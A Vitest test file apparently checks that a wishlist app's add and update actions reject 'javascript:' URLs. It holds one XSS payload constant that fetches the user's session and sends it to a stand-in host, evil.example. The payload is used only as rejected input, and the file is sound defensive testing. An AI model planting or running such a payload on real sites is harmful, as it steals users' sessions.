import { beforeEach, describe, expect, it, vi } from "vitest";
import { groupMembers } from "@/lib/db/schema";

/**
 * Server actions touch the database, the session and the activity log. Everything
 * behind those seams is mocked so the tests exercise only the action's own
 * validation logic.
 */
const { mockDb, inserted, updated } = vi.hoisted(() => {
  const inserted: Array<Record<string, unknown>> = [];
  const updated: Array<Record<string, unknown>> = [];
  const mockDb = {
    select: vi.fn(),
    insert: vi.fn(),
    update: vi.fn(),
    delete: vi.fn(),
  };
  return { mockDb, inserted, updated };
});

vi.mock("@/lib/db", () => ({ getDb: () => mockDb }));
vi.mock("@/lib/auth-guards", () => ({
  requireUser: vi.fn(async () => ({ user: { id: "user-1" } })),
}));
vi.mock("@/lib/activity", () => ({ logActivity: vi.fn(async () => {}) }));
vi.mock("@/lib/storage", () => ({ deleteFile: vi.fn(async () => {}) }));
vi.mock("next/cache", () => ({ revalidatePath: vi.fn() }));

import { addWishlistItem, updateWishlistItem } from "@/app/actions/wishlist";

const XSSIH_PAYLOAD =
  "javascript:fetch('/api/auth/get-session').then(r=>r.json()).then(s=>fetch('https://evil.example/steal?session='+encodeURIComponent(JSON.stringify(s))))";

function formDataWith(fields: Record<string, string>) {
  const fd = new FormData();
  for (const [key, value] of Object.entries(fields)) fd.set(key, value);
  return fd;
}

beforeEach(() => {
  inserted.length = 0;
  updated.length = 0;
  vi.clearAllMocks();

  // assertGroupAccess selects membership rows from group_members; ownItem selects
  // the wish-list item itself. Key the stubbed result off the table passed to from().
  mockDb.select.mockImplementation(() => ({
    from: (table: unknown) => ({
      where: async () =>
        table === groupMembers
          ? [{ id: "membership-1" }]
          : [{ id: "item-1", userId: "user-1", groupId: "group-1", imagePath: null }],
    }),
  }));
  mockDb.insert.mockImplementation(() => ({
    values: async (values: Record<string, unknown>) => {
      inserted.push(values);
    },
  }));
  mockDb.update.mockImplementation(() => ({
    set: (values: Record<string, unknown>) => ({
      where: async () => {
        updated.push(values);
      },
    }),
  }));
});

describe("wishlist actions: url scheme validation (issue #9)", () => {
  it("stores an https url as-is (control: legit links keep working)", async () => {
    await addWishlistItem("group-1", formDataWith({ title: "Coffee maker", url: "https://example.com/coffee" }));
    expect(inserted).toHaveLength(1);
    expect(inserted[0]).toMatchObject({ url: "https://example.com/coffee" });
  });

  it("rejects a javascript: url when adding an item", async () => {
    await expect(
      addWishlistItem("group-1", formDataWith({ title: "Free gift", url: XSSIH_PAYLOAD })),
    ).rejects.toThrow(/link/i);
    expect(inserted).toHaveLength(0);
  });

  it("rejects a javascript: url when updating an item", async () => {
    await expect(
      updateWishlistItem("item-1", formDataWith({ title: "Free gift", url: XSSIH_PAYLOAD })),
    ).rejects.toThrow(/link/i);
    expect(updated).toHaveLength(0);
  });
});
